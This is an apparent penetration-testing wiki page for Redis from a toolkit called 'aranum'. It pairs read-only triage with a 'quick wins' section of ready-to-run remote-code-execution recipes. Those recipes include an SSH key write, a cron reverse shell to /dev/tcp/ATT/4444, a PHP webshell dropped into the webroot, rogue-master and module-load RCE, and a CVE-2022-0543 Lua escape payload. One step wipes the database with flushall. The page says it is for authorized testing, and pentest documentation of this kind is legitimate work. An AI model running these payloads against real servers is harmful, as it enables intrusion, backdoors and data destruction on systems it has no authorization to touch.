---
service: redis
title: Redis
ports: 6379, 6380, 26379
aliases: redis-server, redis-sentinel
---

# Redis — quick wins

**When you see it:** 6379/tcp (data node), 6380/tcp (common secondary / TLS alternate),
or **26379/tcp (Sentinel)** open. A `PONG` to `PING` proves only that `PING` is permitted
— it does **not** by itself imply `CONFIG`, `SAVE`, `EVAL`, `MODULE`, or replication
rights are granted. The classification you actually want comes from `INFO`: an
`unauth` node (any `redis_version:` line returned without `NOAUTH`) is the
code-execution surface; a `NOAUTH` reply means the server requires AUTH and the next
step is the passlist helper, not an exploit path; a `WRONGPASS` / `NOPERM` / `ACL`
reply means you've got some credential but the current identity is ACL-restricted —
check what commands it can actually run before firing a path. **Also check TLS**: if a
plaintext INFO returns garbage or silence, retry over `rediss` (`redis-cli --tls`);
the dispatcher does this automatically and saves the TLS result alongside.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the target — get
> sign-off and clean up (`CONFIG SET dir`/`dbfilename` back, remove keys) afterwards.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-redis.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-redis.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `6379, 6380, 26379`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `database-client`
- `nmap`

### Phase catalog

- **1 / discovery** — Redis connectivity check
- **2 / enumeration** — Unauth read/write exposure checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
redis-cli -h H ping                 # PONG = PING allowed (not "full access")
redis-cli -h H info server          # redis_version, os, arch — the real reachability test
redis-cli -h H --tls info server    # retry over rediss if plaintext returned garbage
redis-cli -h H info replication     # role:master|slave (matters for replication RCE)
redis-cli -h H config get dir       # may be denied under ACL / rename-command
redis-cli -h H config get protected-mode requirepass
redis-cli -h H --scan | head        # sample keys; DBSIZE for count

# Sentinel — even when the data port is filtered, 26379 leaks master IP/port:
redis-cli -h H -p 26379 sentinel masters
```

**Decision gate before picking an RCE path.** Confirm, in order: (a) which `INFO`
reply class you have (unauth / NOAUTH / ACL-restricted / TLS-only / Sentinel —
`enum-redis.sh` tags this for you); (b) that the specific commands your chosen
path needs (`CONFIG`, `SAVE`, `EVAL`, `MODULE LOAD`, `SLAVEOF`) are actually
permitted — hardened deploys rename them to empty strings; (c) for any write-based
path, that `CONFIG GET dir` returns a path the redis user can actually write to.
Only then run a ✏️ step.

## Quick wins

### SSH authorized_keys write → shell ✏️
```sh
ssh-keygen -t rsa -f ./k -N ''            # your throwaway key
(echo; echo; cat k.pub; echo) > kf
redis-cli -h H flushall                   # ⚠ destructive — only with sign-off
cat kf | redis-cli -h H -x set pwn
redis-cli -h H config set dir /root/.ssh  # or /home/USER/.ssh
redis-cli -h H config set dbfilename authorized_keys
redis-cli -h H save
ssh -i k root@H
```
*Why:* SAVE writes the RDB (which contains your key surrounded by binary) to
`<dir>/<dbfilename>`; sshd ignores the junk lines and accepts the valid key. Needs the
redis user to own a writable `.ssh` and key-auth enabled.

### Cron reverse shell ✏️
```sh
redis-cli -h H config set dir /var/spool/cron/crontabs   # Debian/Ubuntu; RHEL: /var/spool/cron
redis-cli -h H config set dbfilename root
redis-cli -h H set x $'\n\n* * * * * bash -i >& /dev/tcp/ATT/4444 0>&1\n\n'
redis-cli -h H save
```
*Why:* writes a crontab for the redis user. Low success on modern distros (cron rejects
world-writable / bad-perm crontabs), but free to try where redis runs as root.

### Webshell to webroot ✏️
```sh
redis-cli -h H config set dir /var/www/html
redis-cli -h H config set dbfilename shell.php
redis-cli -h H set x '<?php system($_GET["c"]); ?>'
redis-cli -h H save
# curl "http://H/shell.php?c=id"
```
*Why:* only if Redis and a web server share the host and you know the webroot.

### Master–slave replication RCE (version-dependent) ✏️
*Use the repo helper — it automates the rogue-master + module load:*
```sh
python3 standalones/redis/redis-rogue-master.py --target H --exploit -- id
```
*Why:* you stand up a rogue master, `SLAVEOF` the target to it, push a malicious module
over the replication stream, `MODULE LOAD` it, and run commands. Works without a
writable **host** filesystem — but it is **not** path-free: the rogue-master flow needs
`CONFIG SET dir` + `CONFIG SET dbfilename` to land the `.so` somewhere the redis user
can write, then `MODULE LOAD` against that path. **Redis 7.x blocks runtime module
loading** (requires `enable-module-command yes`, off by default); treat module-load RCE
as broken on 7.x until proven otherwise and pivot to the Lua/EVAL path
(`standalones/redis/redis-rce-lua.sh`) or the CVE-2022-0543 sandbox-escape below.
(Manual path: RedisModules-ExecuteCommand / redis-rogue-server.)

### Module load RCE (if you can already drop a file) ✏️
```sh
redis-cli -h H module load /tmp/exp.so
redis-cli -h H system.exec "id"
```
*Why:* loads a native module exposing `system.exec`. Needs Redis ≥4 and a path you control.

### Lua sandbox escape — CVE-2022-0543 ✏️
```sh
redis-cli -h H eval 'local o=package.loadlib("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0","luaopen_io");local i=o();return i.popen("id"):read("*a")' 0
```
*Why:* Debian/Ubuntu packaged Redis left the Lua `package`/`io` libs reachable — `EVAL`
alone gives RCE, no `CONFIG` needed. Try this first on Debian-family targets.

## aranum helpers
- `enum-redis.sh` — classification + evidence collector (no write, no exploit). Uses
  `redis-cli` where present and a `/dev/tcp` fallback otherwise — **not** `nc`. Per
  target port it writes:
  - `info_<port>.txt` (plaintext `INFO`), and on garbage/silence a TLS retry at
    `info_tls_<port>.txt`, which is used when `redis_version:` appears there (the
    dispatcher emits a `rediss` hit in that case).
  - `clients_<port>.txt` from `CLIENT LIST` (useful for seeing who else is connected).
  - On port 26379, `sentinel_<port>.txt` from `SENTINEL masters` — reveals the real
    master IP/port even when the data port is filtered.
  - Finally `nmap-redis.{nmap,gnmap,xml}` for every discovered port (not just 6379)
    with `redis-info` NSE.
  Reply classification feeds `_hints.txt`: `UNAUTH Redis` (CRITICAL), `requires AUTH`
  (passlist spray via `redis-quickwin.sh --passlist`), or `ACL-restricted` (check what
  commands the current identity can actually run before picking a path). CVE-2022-0543
  is auto-flagged when `INFO` shows Debian/Ubuntu `os:`.
- `standalones/redis/redis-rogue-master.py` — replication-based RCE (`--exploit`);
  version-gated by the 7.x `enable-module-command` default.
- `standalones/redis/redis-rce-ssh.sh` — automated authorized_keys write (`--write`).
- `standalones/redis/redis-rce-module.sh` — module-load RCE (`--exploit`).
- `standalones/redis/redis-rce-lua.sh` — EVAL/Lua RCE surface, the fall-back path on
  Redis 7.x where module loading is blocked.
- `standalones/redis/redis-lateral.sh`, `redis-quickwin.sh` — lateral / fast checks;
  `redis-quickwin.sh --passlist` is the follow-up on NOAUTH walls.

`redis-cli` is preferred but not required: when it is not installed the dispatcher falls back to `/dev/tcp` for the raw INFO push and emits a dependency-skipping line recording the fallback, so the operator knows the hit came from the stdlib path rather than the Redis client.


## Gotchas
- A `NOAUTH` / `Authentication required` reply ≠ "move on". `enum-redis.sh` tags it
  explicitly so the follow-up is a controlled passlist spray via
  `standalones/redis/redis-quickwin.sh --passlist`, not a guess-and-abandon. Weak
  shared passwords are the norm on self-hosted Redis.
- A `WRONGPASS` / `NOPERM` / `ACL` reply is a **different** state from NOAUTH — you've
  authenticated as *some* user but the ACL blocks the command. Run `ACL WHOAMI` / `ACL
  LIST` first to see what the current identity can actually do; don't retry the same
  command assuming it's a credential problem.
- `protected-mode yes` + bound to loopback → not remotely reachable even if "open".
- Hardened deploys `rename-command CONFIG ""` / `MODULE ""` — the write and module
  paths die silently; replication RCE may still work on <7.x, Lua/EVAL path is the
  7.x fallback.
- Redis 7.x blocks runtime module loading by default (`enable-module-command no`) —
  the rogue-master path fails even when `MODULE` isn't renamed. Confirm the server's
  major version from `INFO` before spending time on a module-load path.

## Sources
- HackTricks `6379-pentesting-redis`; Hackviser Redis; RouteZero Redis cheat sheet;
  Knownsec404 "RCE via master-slave replication"; CVE-2022-0543 advisories.

The dispatcher writes a product fingerprint line when it detects TLS (rediss://) or
a Sentinel topology — the detected vendor platform changes the attack path (plain
Redis vs Sentinel master/replica vs TLS-wrapped managed service like ElastiCache).

<!-- rev10:capabilities:start -->
<!-- synced from enum-redis.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--help`
- `--port`
- `--targets`
- `--timeout`
- `--write`

### External tools used

`nc`, `nmap`, `redis-cli`

### CVEs / KB references

- [CVE-2022-0543](https://nvd.nist.gov/vuln/detail/CVE-2022-0543)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-redis.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `redis:7-alpine`

**Wire-protocol surface:** redis:7-alpine serves Redis on 6379/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `5.55s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

